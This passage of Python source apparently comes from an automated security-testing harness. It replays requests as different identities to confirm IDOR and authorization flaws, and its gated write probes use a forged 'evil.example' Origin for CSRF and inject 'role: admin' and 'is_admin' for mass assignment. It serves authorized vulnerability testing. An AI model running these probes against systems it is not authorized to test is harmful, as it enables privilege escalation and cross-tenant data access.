                    f_ctx = _build_ctx(task, actor_id="anonymous", req_method="GET", req_url=endpoint, req_headers=raw_forged_hdrs, resp=forged_resp, runtime=runtime, baseline={"actor": "anonymous", "url": endpoint, "method": "GET", "status": bare.status_code, "headers": _lower_headers(getattr(bare, "headers", None)), "body": bare.text or ""}, contrast={"actor": "anonymous", "url": endpoint, "method": "GET", "status": f_st, "headers": _lower_headers(getattr(forged_resp, "headers", None)), "body": f_text}, extra=own_extra())
                    f_verdict = _pin_task_resource(evidence_assert.assess_evidence("unauth_access", f_text, json.dumps({"url": endpoint, "headers": raw_forged_hdrs}, ensure_ascii=False), f_st, "", context=f_ctx, proposition={"principal": "anonymous", "action": "GET", "resource": endpoint}), endpoint)
                    if bool(f_verdict.get("passed")) and bool(f_verdict.get("supported")):
                        f_reason, safe_hdrs, f_out_ref = str(f_verdict.get("reason") or ""), auth.redact(raw_forged_hdrs), f_ref.strip()
                        ev_refs_f = [r for r in dict.fromkeys((bare_ref, low_priv_ref, f_out_ref)) if r]
                        f_att = _build_att(f_st, safe_text, True, f_reason, actor_id="anonymous")
                        if isinstance(f_att.get("request"), dict):
                            f_att["request"]["headers"] = safe_hdrs
                        f_att.update(_verdict_attempt_fields(f_verdict))
                        attach_att(f_att, ev_ref=f_out_ref, ev_refs=ev_refs_f, log_path=flp, audit_line=fln)
                        rec_out = {"result_head": json.dumps({"body_head": safe_text[:600]}, ensure_ascii=False), "evidence_body": ""}
                        return _commit_confirmed_finding(task, [f_att], attempts_out, attack=attack, endpoint=endpoint, method="GET", title=f"{attack}：{endpoint}（{f_reason[:80]}）", model_evidence=safe_text, request={"method": "GET", "url": endpoint, "headers": safe_hdrs, "body": None}, response_short=safe_text, evidence_ref=f_out_ref, evidence_refs=ev_refs_f, source="harness:multi_actor_replay", reason=f_reason, verdict=f_verdict, outputs_dict=(outputs.extract_from_record(rec_out, f_out_ref) if f_out_ref else {}))

    orig_id = task_auth.get("identity_id")
    contrast_id, contrast_resp, contrast_ref, contrast_ln, contrast_lp = "anonymous", bare, bare_ref, bln, blp
    sessions = dict(task_auth.get("sessions")) if isinstance(task_auth.get("sessions"), dict) else {}
    non_anon = [k for k in sessions if k != "anonymous"]
    patched_task_sessions = False
    if attack in ("func_authz", "idor") and not non_anon and not has_fixed and not task.get("anonymous") and not task_auth.get("auth_conflict") and ep_origin and isinstance(auth_ctx, dict):
        _hydrate_origin_sessions(sessions, auth_ctx, ep_origin)
        non_anon = [k for k in sessions if k != "anonymous"]
        patched_task_sessions = bool(non_anon and isinstance(task_auth, dict))

    picked_id = ref_actor_id = None
    clean_non_anon = []
    if attack in ("func_authz", "idor") and non_anon:
        import slot_asserts as _sa
        if has_fixed:
            fixed_id = raw_fixed.strip() if isinstance(raw_fixed, str) and raw_fixed.strip() else orig_id
            if not fixed_id or fixed_id not in non_anon:
                return _fail(f"固定身份/会话固定任务未在已装配会话中找到指定主体（{fixed_id or 'none'}），已拒绝切换其他身份", actor_id=str(fixed_id or "anonymous"), error_code="fixed_identity_unavailable", ev_ref=bare_ref, ev_refs=[bare_ref], log_path=blp, audit_line=bln)
            if _actor_dict(fixed_id, runtime, origin=ep_origin).get("conflicts"):
                return _fail(f"固定主体（{fixed_id}）存在角色/租户声明冲突，已拒绝对照重放", actor_id=fixed_id, error_code="identity_claims_conflict", ev_ref=bare_ref, ev_refs=[bare_ref], log_path=blp, audit_line=bln)
            picked_id = fixed_id
        else:
            if not (clean_non_anon := [iid for iid in non_anon if not _actor_dict(iid, runtime, origin=ep_origin).get("conflicts")]):
                return _fail("全部已装配主体均存在声明冲突，已拒绝对照重放", error_code="identity_claims_conflict", ev_ref=bare_ref, ev_refs=[bare_ref], log_path=blp, audit_line=bln)
            if attack == "func_authz":
                low_priv = [iid for iid in clean_non_anon if str(_actor_dict(iid, runtime, origin=ep_origin).get("role") or "").lower() not in _sa._ADMIN_ROLES]
                picked_id = low_priv[-1] if low_priv else clean_non_anon[-1]
                high_priv, others = [iid for iid in clean_non_anon if iid != picked_id and iid not in low_priv], [iid for iid in clean_non_anon if iid != picked_id]
                ref_actor_id = high_priv[0] if high_priv else (others[0] if others else None)
            else:
                prepared = task_auth.get("contrast") if isinstance(task_auth.get("contrast"), (list, tuple)) else []
                prov = task.get("l0_provenance") if isinstance(task.get("l0_provenance"), dict) else {}
                obs_by, obs_team = str(prov.get("observed_by") or "").strip(), str(prov.get("source_identity_team") or "").strip().lower()
                _, owner_ident_sel, owner_team_sel = _lookup_nonpublic_owner(l0_ownership_index, endpoint, auth_ctx, ep_origin)
                if prepared and isinstance(prepared[0], str) and prepared[0] in clean_non_anon:
                    picked_id = prepared[0]
                    if len(prepared) >= 2 and isinstance(prepared[1], str) and prepared[1] in clean_non_anon and prepared[1] != picked_id:
                        ref_actor_id = prepared[1]
                else:
                    eff_obs_by, eff_obs_team = (owner_ident_sel or obs_by), (owner_team_sel or obs_team)
                    if eff_obs_by or eff_obs_team:
                        pool = [iid for iid in clean_non_anon if str(_actor_dict(iid, runtime, origin=ep_origin).get("role") or "").strip().lower() not in _sa._ADMIN_ROLES] or clean_non_anon
                        cross_team = [iid for iid in pool if iid != eff_obs_by and eff_obs_team and str(_actor_dict(iid, runtime, origin=ep_origin).get("team") or "").strip().lower() not in ("", eff_obs_team)]
                        other_actor = [iid for iid in pool if iid != eff_obs_by]
                        picked_id = cross_team[0] if cross_team else (other_actor[0] if other_actor else None)
                    picked_id = picked_id or (orig_id if orig_id in clean_non_anon else clean_non_anon[0])
                if not ref_actor_id:
                    if owner_ident_sel and owner_ident_sel in clean_non_anon and owner_ident_sel != picked_id:
                        ref_actor_id = owner_ident_sel
                    elif obs_by and obs_by in clean_non_anon and obs_by != picked_id:
                        ref_actor_id = obs_by
                    else:
                        others = [iid for iid in clean_non_anon if iid != picked_id]
                        p_team_l = str(_actor_dict(picked_id, runtime, origin=ep_origin).get("team") or "").strip().lower()
                        diff_team = [iid for iid in others if p_team_l and str(_actor_dict(iid, runtime, origin=ep_origin).get("team") or "").strip().lower() not in ("", p_team_l)]
                        ref_actor_id = diff_team[0] if diff_team else (others[0] if others else None)

    replay_url = endpoint
    if attack == "idor" and picked_id and ep_origin and not task.get("anonymous") and isinstance(l0_ownership_index, dict):
        cur_own_val, cur_own_iid, _ = _lookup_nonpublic_owner(l0_ownership_index, endpoint, auth_ctx, ep_origin)
        if (contracts.has_placeholders(endpoint) or (cur_own_val and (cur_own_iid == picked_id or _owner_matches_actor(cur_own_val, picked_id)))) and (cross_cands := _cross_identity_candidate_urls(endpoint, l0_ownership_index, current_actor=picked_id, limit=4)):
            replay_url = cross_cands[0]

    if attack == "idor" and picked_id and ep_origin and not task.get("anonymous") and os.environ.get("FX_TENANT_PARAM_REPLAY", "1").strip() != "0":
        actor_team = str(_actor_dict(picked_id, runtime, origin=ep_origin).get("team") or "").strip()
        peer_team = ""
        if actor_team:
            for cand_id in ([ref_actor_id] if ref_actor_id else []) + [iid for iid in clean_non_anon if iid != picked_id]:
                if (cand_pt := str(_actor_dict(cand_id, runtime, origin=ep_origin).get("team") or "").strip()) and cand_pt.lower() != actor_team.lower():
                    peer_team = cand_pt
                    if not ref_actor_id and not has_fixed and cand_id in clean_non_anon:
                        ref_actor_id = cand_id
                    break
            if not peer_team and isinstance(auth_ctx, dict):
                for item in auth_ctx.get("identities") or ():
                    if isinstance(item, dict) and (cand_iid := str(item.get("identity_id") or "").strip()) and cand_iid not in ("anonymous", picked_id) and contracts.url_origin(str(item.get("origin") or auth_ctx.get("origin") or "")) == ep_origin and (auth._is_verified_record(item.get("verified")) or item.get("source") in ("human-hot-inject", "derived-artifact")):
                        cand_actor = _actor_dict(cand_iid, runtime, origin=ep_origin)
                        if not cand_actor.get("conflicts") and (cand_pt := str(cand_actor.get("team") or "").strip()) and cand_pt.lower() != actor_team.lower():
                            peer_team = cand_pt
                            break
        if actor_team and peer_team:
            try:
                sp_ep = urllib.parse.urlsplit(endpoint)
                q_pairs = urllib.parse.parse_qsl(sp_ep.query, keep_blank_values=True)
            except ValueError:
                sp_ep, q_pairs = None, []
            t_keys = {k.lower() for k in evidence_assert._TENANT_KEYS}
            if sp_ep is not None and not any(k.lower() in t_keys and (v or "").strip() and (v or "").strip().lower() != actor_team.lower() for k, v in q_pairs):
                rewritten, new_q = False, []
                for k, v in q_pairs:
                    if not rewritten and k.lower() in t_keys and (not (v or "").strip() or (v or "").strip().lower() == actor_team.lower()):
                        new_q.append((k, peer_team))
                        rewritten = True
                    else:
                        new_q.append((k, v))
                if not rewritten:
                    rc_obj = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
                    if hit_dk := next((dk.strip() for dk in list(rc_obj.get("query_params") or ()) + list(task.get("focus_params") or ()) if isinstance(dk, str) and dk.strip().lower() in t_keys), ""):
                        new_q.append((hit_dk, peer_team))
                        rewritten = True
                if rewritten:
                    cand_u = urllib.parse.urlunsplit((sp_ep.scheme, sp_ep.netloc, sp_ep.path, urllib.parse.urlencode(new_q, doseq=True), ""))
                    if contracts.url_origin(cand_u) == ep_origin and not contracts.has_ambiguous_url_syntax(cand_u):
                        replay_url = cand_u

    if replay_url != endpoint:
        try:
            rb_bare = iso_fn("GET", replay_url, timeout=10, verify=False)
            rb_ref, rbln, rblp = audit_fn(rundir, method="GET", url=replay_url, status=rb_bare.status_code, body=rb_bare.text or "", identity="anonymous", source="multi_actor_replay", extra={"phase": "anonymous_tenant_baseline"})
            if isinstance(rb_ref, str) and rb_ref.strip():
                bare, bare_ref, bln, blp = rb_bare, rb_ref.strip(), rbln, rblp
        except Exception:                                         # noqa: BLE001
            pass

    if picked_id:
        try:
            with _switched_identity(task_auth, sessions, picked_id, patch_sessions=patched_task_sessions, restore_id=orig_id, check_restore_in_sessions=True):
                new_resp = _call_as_actor(req_fn, picked_id, sessions, "GET", replay_url, timeout=10, allow_redirects=False)
        except Exception as exc:                                  # noqa: BLE001
            return _fail(f"多身份对照重放请求失败（{picked_id}）：{type(exc).__name__}", actor_id=picked_id, error_code="contrast_request_error", ev_ref=bare_ref, ev_refs=[bare_ref], log_path=blp, audit_line=bln)
        if not isinstance(actual_used := getattr(new_resp, "identity_used", None), str) or not (used_id := actual_used.strip()):
            return _fail("多身份对照重放响应缺少实际执行身份（identity_used），已拒绝归因", actor_id="unknown", error_code="missing_identity_used", status_code=getattr(new_resp, "status_code", None), body_text=(getattr(new_resp, "text", None) or ""), ev_ref=bare_ref, ev_refs=[bare_ref], log_path=blp, audit_line=bln)
        try:
            new_ref, new_ln, new_lp = audit_fn(rundir, method="GET", url=replay_url, status=new_resp.status_code, body=new_resp.text or "", identity=used_id, source="multi_actor_replay", extra={"phase": "low_priv_replay" if attack == "func_authz" else "idor_auth_replay"})
        except Exception as exc:                                  # noqa: BLE001
            return _fail(f"多身份对照重放审计落盘失败（{used_id}）：{type(exc).__name__}", actor_id=used_id, error_code="contrast_audit_error", status_code=getattr(new_resp, "status_code", None), body_text=(getattr(new_resp, "text", None) or ""), ev_ref=bare_ref, ev_refs=[bare_ref], log_path=blp, audit_line=bln)
        if not isinstance(new_ref, str) or not new_ref.strip():
            return _fail(f"多身份对照重放审计未返回有效证据指针（{used_id}），已拒绝归因", actor_id=used_id, error_code="contrast_audit_ref_missing", status_code=getattr(new_resp, "status_code", None), body_text=(getattr(new_resp, "text", None) or ""), ev_ref=bare_ref, ev_refs=[bare_ref], log_path=blp, audit_line=bln)
        if picked_id and used_id != picked_id and has_fixed:
            return _fail(f"多身份对照重放实际身份（{used_id}）与固定预期身份（{picked_id}）不一致，已拒绝归因", actor_id=used_id, error_code="identity_mismatch", status_code=getattr(new_resp, "status_code", None), body_text=(getattr(new_resp, "text", None) or ""), ev_ref=new_ref, ev_refs=[r for r in dict.fromkeys((bare_ref, new_ref)) if r], log_path=new_lp, audit_line=new_ln)
        contrast_id, contrast_resp, contrast_ref, contrast_ln, contrast_lp = used_id, new_resp, new_ref, new_ln, new_lp

    ref_actor_side, ref_actor_ref = None, ""
    if ref_actor_id and ref_actor_id != contrast_id and ref_actor_id in sessions:
        try:
            with _switched_identity(task_auth, sessions, ref_actor_id, patch_sessions=patched_task_sessions, restore_id=orig_id, check_restore_in_sessions=True):
                ref_resp = _call_as_actor(req_fn, ref_actor_id, sessions, "GET", replay_url, timeout=10, allow_redirects=False)
                if isinstance(ref_actual := getattr(ref_resp, "identity_used", None), str) and ref_actual.strip() == ref_actor_id:
                    r_ref, _, _ = audit_fn(rundir, method="GET", url=replay_url, status=ref_resp.status_code, body=ref_resp.text or "", identity=ref_actor_id, source="multi_actor_replay", extra={"phase": "reference_actor_replay"})
                    if isinstance(r_ref, str) and (ref_actor_ref := r_ref.strip()):
                        ra_meta = _actor_dict(ref_actor_id, runtime, origin=ep_origin)
                        ref_actor_side = {"identity": ref_actor_id, "role": ra_meta.get("role"), "team": ra_meta.get("team"), "status": ref_resp.status_code, "body_len": len(ref_resp.text or ""), "body_preview": (ref_resp.text or "")[:160], "evidence_ref": ref_actor_ref}
        except Exception:                                         # noqa: BLE001
            ref_actor_side = None

    b_meta = _actor_dict(contrast_id, runtime, origin=ep_origin) if contrast_id != "anonymous" else {}
    three_way_diff = authz_queue.summarize_three_way_diff(
        ref_actor_side,
        {"identity": contrast_id, "role": b_meta.get("role"), "team": b_meta.get("team"), "status": contrast_resp.status_code, "body_len": len(contrast_resp.text or ""), "body_preview": (contrast_resp.text or "")[:160], "evidence_ref": contrast_ref} if contrast_id != "anonymous" else None,
        {"identity": "anonymous", "status": bare.status_code, "body_len": len(bare.text or ""), "body_preview": (bare.text or "")[:160], "evidence_ref": bare_ref},
    )
    eff_req_url = replay_url if contrast_id != "anonymous" else endpoint
    ctx = _build_ctx(
        task, actor_id=contrast_id, req_method="GET", req_url=eff_req_url, resp=contrast_resp, runtime=runtime,
        baseline={"actor": "anonymous", "url": eff_req_url, "method": "GET", "status": bare.status_code, "request_headers": _lower_headers(getattr(getattr(bare, "request", None), "headers", None) or {}), "headers": _lower_headers(bare.headers), "body": bare.text or ""},
        contrast={"actor": contrast_id, "url": eff_req_url, "method": "GET", "status": contrast_resp.status_code, "request_headers": _lower_headers(getattr(getattr(contrast_resp, "request", None), "headers", None) or {}), "headers": _lower_headers(contrast_resp.headers), "body": contrast_resp.text or ""},
        extra=own_extra(),
    )
    verdict = _pin_task_resource(evidence_assert.assess_evidence(kind, contrast_resp.text or "", json.dumps({"method": "GET", "url": eff_req_url}), contrast_resp.status_code, "", context=ctx, proposition={"principal": contrast_id, "action": "GET", "resource": endpoint}), endpoint)
    if picked_id and contrast_id != picked_id and verdict.get("tier") in (evidence_assert.TIER_T2, evidence_assert.TIER_T3):
        return _fail(f"多身份对照重放实际身份（{contrast_id}）与预期切换身份（{picked_id}）不一致，拒绝以非预期身份产出线索或确认结论", actor_id=contrast_id, error_code="identity_mismatch", status_code=getattr(contrast_resp, "status_code", None), body_text=(getattr(contrast_resp, "text", None) or ""), ev_ref=contrast_ref or bare_ref, ev_refs=[r for r in dict.fromkeys((bare_ref, contrast_ref)) if r], log_path=contrast_lp, audit_line=contrast_ln)
    passed, reason = bool(verdict.get("passed")), str(verdict.get("reason") or "")
    ev_refs = [r for r in dict.fromkeys((bare_ref, ref_actor_ref, contrast_ref)) if r]
    att = _build_att(contrast_resp.status_code, contrast_resp.text or "", passed, reason, actor_id=contrast_id, req_url=eff_req_url)
    att.update(_verdict_attempt_fields(verdict), three_way_diff=three_way_diff)
    attach_att(att, ev_ref=contrast_ref or bare_ref, ev_refs=ev_refs, log_path=contrast_lp, audit_line=contrast_ln)
    if not passed:
        if verdict.get("tier") == evidence_assert.TIER_T2 and _emit_t2_enabled() and bool(task.get("task_id")):
            try:
                fnd = _t2_finding_for(task, verdict, attack=attack, endpoint=endpoint, method="GET", reason=reason, evidence_ref=contrast_ref or bare_ref, evidence_refs=ev_refs, body=contrast_resp.text or "", source="harness:multi_actor_replay")
            except Exception as exc:                              # noqa: BLE001
                return _fail(f"T2 finding 构造异常：{type(exc).__name__}", actor_id=contrast_id, error_code="t2_finding_builder_error", status_code=contrast_resp.status_code, body_text=(contrast_resp.text or ""), ev_ref=contrast_ref or bare_ref, ev_refs=ev_refs, log_path=contrast_lp, audit_line=contrast_ln)
            if not _is_valid_finding(fnd):
                return _fail("T2 finding 构造结果无效（缺少 task_id 或 title），已拒绝提交孤立 T2", actor_id=contrast_id, error_code="invalid_t2_finding", status_code=contrast_resp.status_code, body_text=(contrast_resp.text or ""), ev_ref=contrast_ref or bare_ref, ev_refs=ev_refs, log_path=contrast_lp, audit_line=contrast_ln)
            fnd.update(request={"method": "GET", "url": eff_req_url, "body": None}, three_way_diff=three_way_diff)
            _project_assert_fields(att, fnd)
            _append_attempt(att, attempts_out)
            return fnd
        _append_attempt(att, attempts_out)
        return None
    out_ref = contrast_ref or bare_ref or ""
    rec_for_outputs = {"result_head": json.dumps({"body_head": (contrast_resp.text or "")[:600]}, ensure_ascii=False), "evidence_body": ""}
    return _commit_confirmed_finding(task, [att], attempts_out, attack=attack, endpoint=endpoint, method="GET", title=f"{attack}：{endpoint}（{reason[:80]}）", model_evidence=(contrast_resp.text or ""), request={"method": "GET", "url": eff_req_url, "body": None}, response_short=(contrast_resp.text or ""), evidence_ref=contrast_ref or bare_ref, evidence_refs=ev_refs, source="harness:multi_actor_replay", reason=reason, verdict=verdict, outputs_dict=(outputs.extract_from_record(rec_for_outputs, out_ref) if out_ref else {}), extra_fields={"three_way_diff": three_way_diff})


# 原语 2：写前 / 写 / 重放 / 写后通用状态快照差分
_ASSERT_DISABLED = ("state_change_disabled", "state_change 断言已由配置停用（FX_ASSERT_STATE_CHANGE=0）")
_PROBE_DISABLED = ("state_change_probe_disabled", "state_change 主动写探针默认关闭（需显式设置 FX_ALLOW_STATE_CHANGE_PROBE=1 启用）")
_WRITE_UNAUTHORIZED = ("state_change_write_not_authorized", "state_change 主动写探针缺少逐任务显式授权（allow_state_mutation=True），写前拒绝执行")
_FIXTURE_UNRESETTABLE = ("state_change_fixture_not_resettable", "state_change 主动写探针未在任务中声明可复位夹具（resettable_fixture=True），写前拒绝执行")
SNAPSHOT_MISMATCH = ("state_change_pre_snapshot_mismatch", "state_change 缓存写前快照与当前任务 task_id、主体或目标对象 URL 不匹配，写前拒绝执行")
STATE_CHANGE_GATE_REASONS = frozenset(code for code, _ in (_ASSERT_DISABLED, _PROBE_DISABLED, _WRITE_UNAUTHORIZED, _FIXTURE_UNRESETTABLE, SNAPSHOT_MISMATCH))
_SC_INV_KINDS = ("field_unchanged", "field_not", "count_unchanged", "idempotent_repeat", "owner_unchanged", "transition_forbidden", "owner_must_differ", "status_transition_or_repeat", "generic_state_diff")

def resolve_state_probe_allowed(allow_probe=None, *, default=False) -> bool:
    env_probe = os.environ.get("FX_ALLOW_STATE_CHANGE_PROBE")
    if env_probe == "0":
        return False
    return bool(allow_probe) if allow_probe is not None else (True if env_probe == "1" else bool(default))

def state_change_write_gate_error(task, *, allow_probe=None):
    if not isinstance(task, dict) or str(task.get("attack") or "").strip().lower() != "state_change":
        return None, None
    if os.environ.get("FX_ASSERT_STATE_CHANGE", "1") == "0":
        return _ASSERT_DISABLED
    if not resolve_state_probe_allowed(allow_probe):
        return _PROBE_DISABLED
    if task.get("allow_state_mutation") is not True:
        return _WRITE_UNAUTHORIZED
    return _FIXTURE_UNRESETTABLE if task.get("resettable_fixture") is not True else (None, None)

def gate_skip_attempt(make_attempt, task, code, why, *, source, **identity):
    attempt = make_attempt(task, str(task.get("method") or "POST").upper(), str(task.get("endpoint") or ""), "", None, "", False, why, source=source, **identity)
    attempt.update(assert_error=code, skip_reason=code, stop_reason=code, assert_state="not_evaluated", assert_tier=None)
    return attempt

def allowed_readback_urls(task, endpoint=None):
    t = task if isinstance(task, dict) else {}
    ep = str(endpoint if endpoint is not None else (t.get("endpoint") or "")).strip()
    if explicit_raw := contracts.resolve_explicit_readback_urls(t, ep)[0]:
        return list(dict.fromkeys(tools.normalize_url(u) for u in explicit_raw)), True
    inferred = _infer_readback_url(t, ep)
    fallback = list(dict.fromkeys(tools.normalize_url(u) for u in (inferred, ep) if u and not contracts.has_placeholders(u)))
    return fallback, False

def is_bound_state_before(task, pre_snap, task_auth=None):
    if not isinstance(task, dict) or not isinstance(pre_snap, dict):
        return False
    cur_tid, pre_tid = task.get("task_id"), pre_snap.get("task_id")
    if not (isinstance(cur_tid, str) and cur_tid.strip() and isinstance(pre_tid, str) and pre_tid == cur_tid):
        return False
    ta = task_auth if isinstance(task_auth, dict) else {}
    expected_actor = ta.get("identity_id").strip() if isinstance(ta.get("identity_id"), str) else ""
    pre_actor = pre_snap.get("identity").strip() if isinstance(pre_snap.get("identity"), str) else ""
    if not (expected_actor and pre_actor == expected_actor):
        return False
    if "identity_used" in pre_snap and not (isinstance(iu := pre_snap.get("identity_used"), str) and iu.strip() == expected_actor):
        return False
    pre_url = pre_snap.get("url").strip() if isinstance(pre_snap.get("url"), str) else ""
    if not pre_url or contracts.has_placeholders(pre_url):
        return False
    endpoint = str(task.get("endpoint") or "")
    if allowed_urls := allowed_readback_urls(task, endpoint)[0]:
        pre_key = contracts._slot_asserts.comparable_request_key(pre_url)
        return pre_key is not None and any(contracts._slot_asserts.comparable_request_key(u) == pre_key for u in allowed_urls)
    if not endpoint or not contracts.is_target_for_task(task, contracts.endpoint_check(pre_url, endpoint), method="GET", check_task_method=False):
        return False
    try:
        ep_q, pre_q = urllib.parse.urlsplit(endpoint).query, urllib.parse.urlsplit(pre_url).query
    except ValueError:
        return False
    return contracts._query_matches_fixed(ep_q, pre_q) if ep_q else (pre_q == "")

def _check_state_change_snapshot(body, status, inv):
    if not (isinstance(status, int) and not isinstance(status, bool) and 200 <= status < 300):
        return False, ("state_change_pre_snapshot_missing_status" if status is None else "state_change_pre_snapshot_non_2xx"), f"state_change 写前快照缺少显式 2xx 状态码（status={status!r}），写前拒绝执行"
    if not (isinstance(body, str) and body.strip()):
        return False, "state_change_pre_snapshot_empty", "state_change 写前快照正文为空，写前拒绝执行"
    try:
        parsed = json.loads(body, parse_constant=contracts._slot_asserts._reject_json_constant)
    except (TypeError, ValueError, RecursionError):
        return False, "state_change_pre_snapshot_invalid_json", "state_change 写前快照非合法 JSON，写前拒绝执行"
    inv_kind = inv.get("kind") if isinstance(inv, dict) else ""
    if inv_kind in ("status_transition_or_repeat", "generic_state_diff"):
        if not isinstance(parsed, (dict, list)):
            return False, "state_change_pre_snapshot_invalid_json", "state_change 写前快照顶层须为 JSON 对象或数组，写前拒绝执行"
        eff_path = inv.get("path") or ""
    else:
        eff_path = inv.get("path")
    try:
        target_val = evidence_assert._json_pointer(parsed, eff_path)
    except ValueError:
        return False, "state_change_invalid_invariant", "state_change 写前快照缺少 invariant.path 目标字段，写前拒绝执行"
    if inv_kind in ("count_unchanged", "idempotent_repeat") and not isinstance(target_val, list):
        return False, "state_change_invalid_invariant", "计数不变量指向的写前字段不是数组，写前拒绝执行"
    return True, "", ""

def run_state_snapshot_diff(task, attempts, runtime, *, attempts_out=None):
    attack = str(task.get("attack") or "").strip().lower()
    endpoint, method = str(task.get("endpoint") or ""), str(task.get("method") or "POST").upper()
    rundir = runtime.get("rundir")
    req_fn, audit_fn = runtime["request_fn"], runtime["audit_fn"]
    mk_att, attach_att, read_state_fn = runtime["harness_attempt_fn"], runtime["attach_audit_fn"], runtime["read_state_fn"]

    def _pre_skip(skip_code, why_text):
        if attempts_out is not None:
            _append_attempt(gate_skip_attempt(mk_att, task, skip_code, why_text, source=f"{attack}_diff_skipped"), attempts_out)

    if not endpoint:
        return None
    if (gate_err := state_change_write_gate_error(task))[0]:
        _pre_skip(*gate_err)
        return None
    if any(a.get("stop_reason") == "async_accepted_unsettled" or a.get("obs_tag") == "async_accepted_unsettled" for a in (attempts or ())):
        return None

    sc_inv = task.get("invariant") or task.get("invariant_spec")
    if attack == "state_change":
        if not (isinstance(sc_inv, dict) and sc_inv.get("kind") in _SC_INV_KINDS):
            _pre_skip("state_change_invalid_invariant", "state_change 缺少合法 invariant.kind，写前拒绝执行")
            return None
        ik, ip = sc_inv["kind"], sc_inv.get("path")
        bad_ptr = (ip is not None and (not isinstance(ip, str) or (ip and not ip.startswith("/")))) if ik in ("status_transition_or_repeat", "generic_state_diff") else (not isinstance(ip, str) or (ip and not ip.startswith("/")))
        if bad_ptr or (ik == "field_not" and "forbid" not in sc_inv) or (ik == "transition_forbidden" and ("from" not in sc_inv or "to" not in sc_inv)):
            why_inv = "state_change 的 invariant.path 非合法 JSON Pointer，写前拒绝执行" if bad_ptr else ("field_not 缺少 forbid 声明，写前拒绝执行" if ik == "field_not" else "transition_forbidden 缺少 from/to 声明，写前拒绝执行")
            _pre_skip("state_change_invalid_invariant", why_inv)
            return None

    pre_snap, rb_url = runtime.get("state_before"), _infer_readback_url(task, endpoint)
    before_body, before_status, before_ref, pre_pages = "", None, "", {}
    exclude_action = False if (attack == "state_change" or (attack == "mass_assignment" and not _DESTRUCTIVE_ACTION_PATH_RE.search(urllib.parse.unquote(contracts.url_path(endpoint))))) else _action_readback_excluded(task, endpoint)
    if pre_snap is not None and attack == "state_change":
        if not is_bound_state_before(task, pre_snap, runtime.get("task_auth")):
            _pre_skip(*SNAPSHOT_MISMATCH)
            return None
        rb_url = str(pre_snap.get("url")) if pre_snap.get("url") else rb_url
        before_body, before_status, before_ref = str(pre_snap.get("body") or ""), pre_snap.get("status"), str(pre_snap.get("audit_ref") or "")
    elif isinstance(pre_snap, dict) and pre_snap.get("body") and not attempts:
        rb_url = str(pre_snap.get("url")) if pre_snap.get("url") else rb_url
        before_body, before_status, before_ref = str(pre_snap.get("body") or ""), pre_snap.get("status"), str(pre_snap.get("audit_ref") or "")
        if rb_url:
            pre_pages[rb_url] = {"url": rb_url, "body": before_body, "status": before_status, "ref": before_ref, "content_type": ""}
    if attack != "state_change":
        action_base = endpoint.split("?", 1)[0].rstrip("/")
        pre_urls = [u for u in discover_readback_candidates(task, endpoint, runtime=runtime) if u not in pre_pages and not (exclude_action and str(u).split("?", 1)[0].rstrip("/") == action_base)][:5]
        pre_pages.update(_read_readback_pages(req_fn, audit_fn, rundir, pre_urls, f"{attack}_pre_snapshot", limit=5))
        if not before_body and (chosen := next((p for p in pre_pages.values() if isinstance(p.get("status"), int) and 200 <= p["status"] < 300 and str(p.get("body") or "").strip()), None)) is not None:
            rb_url, before_body, before_status, before_ref = chosen["url"], chosen["body"], chosen["status"], chosen.get("ref") or ""
    elif not before_body and rb_url:
        try:
            before_body, before_status, before_ref, _, _ = read_state_fn(rundir, rb_url)
        except Exception:                                         # noqa: BLE001
            before_body, before_status, before_ref = "", None, ""

    if attack == "state_change":
        ok_pre, err_c, err_w = _check_state_change_snapshot(before_body, before_status, sc_inv)
        if not ok_pre:
            _pre_skip(err_c, err_w)
            return None

    rc = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
    _, obs_b, obs_enc = _observed_2xx_attempt_params(attempts, endpoint, method) if attack != "state_change" else ([], [], "")
    if obs_enc and isinstance(task, dict) and not rc.get("content_type"):
        task = dict(task, _obs_encoding=obs_enc)
    b_params = list(dict.fromkeys(contracts.sanitize_param_names(rc.get("body_params") or ()) + list(obs_b)))
    if attack == "csrf":
        cn = uuid.uuid4().hex[:8]
        payload_dict = {k: (f"parallax_{cn}@example.org" if "mail" in k.lower() else f"parallax_{cn}") for k in b_params[:4]}
    else:
        payload_dict = {k: "test" for k in b_params[:4]}
    req_headers = {"Origin": "https://evil.example"} if attack == "csrf" else {}
    if attack == "mass_assignment":
        priv_roles = _blackboard_priv_roles(rundir, contracts.url_origin(endpoint))
        payload_dict.update({"role": (priv_roles[0] if priv_roles else "admin"), "is_admin": True})
        rw_diffs = task.get("rw_privilege_diff") if isinstance(task.get("rw_privilege_diff"), list) else []
        for rd in rw_diffs[:4]:
            if isinstance(rd, dict) and isinstance(rd.get("field"), str) and rd["field"].strip() and "inject_value" in rd:
                payload_dict.setdefault(rd["field"].strip(), rd["inject_value"])
        if not rw_diffs and pre_pages:
            try:
                for rd in contracts.compute_read_write_privilege_diff([p.get("body") if isinstance(p, dict) else p for p in pre_pages.values()], rc)[:4]:
                    payload_dict.setdefault(rd["field"], rd["inject_value"])
            except Exception:                                     # noqa: BLE001
                pass

    use_form = attack == "csrf" or (rc.get("content_type") == "application/x-www-form-urlencoded" and attack != "mass_assignment")
    req_body_str = urllib.parse.urlencode(payload_dict, doseq=True) if use_form else json.dumps(payload_dict, ensure_ascii=False)
    send_kw = {"headers": req_headers, "timeout": 10, "allow_redirects": False, ("data" if use_form else "json"): payload_dict}
    try:
        if attack in ("state_change", "csrf"):
            resp1, used_encoding = req_fn(method, endpoint, **send_kw), ("form" if use_form else "json")
        else:
            resp1, used_encoding, req_body_str = _send_write_with_contract(req_fn, task, method, endpoint, payload_dict, headers=req_headers)
    except Exception as exc:                                      # noqa: BLE001
        _pre_skip("state_change_action_error", f"首次状态变更请求异常：{type(exc).__name__}")
        return None
    if resp1 is None:
        _pre_skip("state_change_action_error", "首次状态变更请求未取得响应")
        return None
    act1_ref, act1_ln, act1_lp = audit_fn(rundir, method=method, url=endpoint, request_body=req_body_str, status=resp1.status_code, body=resp1.text or "", identity=getattr(resp1, "identity_used", None), source=f"{attack}_action", extra={"encoding": used_encoding})

    after_body, after_status, after_ref, after_ct = "", None, "", ""
    if attack != "state_change":
        best = _pick_write_readback(task, endpoint, runtime, pre_pages, resp1, "", req_fn=req_fn, audit_fn=audit_fn, rundir=rundir, source=f"{attack}_post_snapshot", exclude_urls=([endpoint] if exclude_action else None))
        if best is not None:
            rb_url, before_body, before_status = best["url"], best["before"], best.get("before_status")
